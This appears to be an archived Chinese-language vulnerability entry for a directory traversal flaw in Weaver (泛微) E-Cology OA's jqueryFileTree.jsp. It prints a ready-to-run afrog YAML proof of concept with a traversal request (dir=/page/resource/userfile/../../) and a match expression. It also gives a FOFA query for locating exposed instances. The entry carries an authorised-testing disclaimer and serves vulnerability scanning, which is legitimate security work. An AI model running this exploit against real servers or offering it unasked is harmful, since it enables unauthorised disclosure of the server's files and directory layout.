---
title: 'e-cology-jqueryfiletree-ile-inclusion: 泛微OA E-Cology jqueryFileTree.jsp 目录遍历漏洞'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: 泛微OA E-Cology
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-cology-jqueryfiletree-ile-inclusion.yaml
biupoc_url: https://poc.biu.life/ti/EL1cWPMc3aQOXdnQb2oyn9xHDkSjJAXOJ3Ej_liT4tKwuo_FFgNvHN8shNyKPLHMLxZIV8nfg9OwBX-JAWLD3hb2iV6cXSBfR-NEb1DhQBMRLRGWp6Jq7oZFxqxB4awrAgoCnCNEZskYoWJWAGU
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA-E-Cology-JqueryFileTree.jsp%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20jqueryFileTree.jsp%20%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.html
- https://qkl.seebug.org/vuldb/ssvid-92362
- https://stack.chaitin.com/poc/detail/844
- https://blog.csdn.net/asanmaoa/article/details/139147368
- https://github.com/Threekiii/Awesome-POC
- https://www.ihonker.com/thread-33373-1-1.html
- https://www.ddpoc.com/DVB-2021-1646.html
---

# e-cology-jqueryfiletree-ile-inclusion: 泛微OA E-Cology jqueryFileTree.jsp 目录遍历漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/EL1cWPMc3aQOXdnQb2oyn9xHDkSjJAXOJ3Ej_liT4tKwuo_FFgNvHN8shNyKPLHMLxZIV8nfg9OwBX-JAWLD3hb2iV6cXSBfR-NEb1DhQBMRLRGWp6Jq7oZFxqxB4awrAgoCnCNEZskYoWJWAGU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：泛微OA E-Cology
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

泛微e-cology是专为大中型企业制作的OA办公系统,支持PC端、移动端和微信端同时办公等，其中 jqueryFileTree.jsp 文件中 dir 参数存在目录遍历漏洞，攻击者通过漏洞可以获取服务器文件目录信息fofa: app="泛微-协同办公OA"

## PoC

```yaml
id: e-cology-jqueryfiletree-ile-inclusion

info:
  name: 泛微OA E-Cology jqueryFileTree.jsp 目录遍历漏洞
  author: zan8in
  severity: high
  description: |-
    泛微e-cology是专为大中型企业制作的OA办公系统,支持PC端、移动端和微信端同时办公等，其中 jqueryFileTree.jsp 文件中 dir 参数存在目录遍历漏洞，攻击者通过漏洞可以获取服务器文件目录信息
    fofa: app="泛微-协同办公OA"
  tags: ecology,directory-traversal
  created: 2023/06/23

rules:
  r0:
    request:
      method: GET
      path: /hrm/hrm_e9/orgChart/js/jquery/plugins/jqueryFileTree/connectors/jqueryFileTree.jsp?dir=/page/resource/userfile/../../
    expression: response.status == 200 && response.body.bcontains(b'index.jsp') && response.body.bcontains(b'PortalCenter.jsp') && response.body.bcontains(b'PortalSettingOperation.jsp')
expression: r0()
```

独立文件：[`pocs/2025/2025_e-cology-jqueryfiletree-ile-inclusion-泛微oa-e-cology-jqueryfiletree-jsp-目录遍历漏洞.yaml`](../../pocs/2025/2025_e-cology-jqueryfiletree-ile-inclusion-泛微oa-e-cology-jqueryfiletree-jsp-目录遍历漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/e-cology-jqueryfiletree-ile-inclusion.yaml
- https://github.com/adysec/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA-E-Cology-JqueryFileTree.jsp%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20jqueryFileTree.jsp%20%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.html
- https://qkl.seebug.org/vuldb/ssvid-92362
- https://stack.chaitin.com/poc/detail/844
- https://blog.csdn.net/asanmaoa/article/details/139147368
- https://github.com/Threekiii/Awesome-POC
- https://www.ihonker.com/thread-33373-1-1.html
- https://www.ddpoc.com/DVB-2021-1646.html
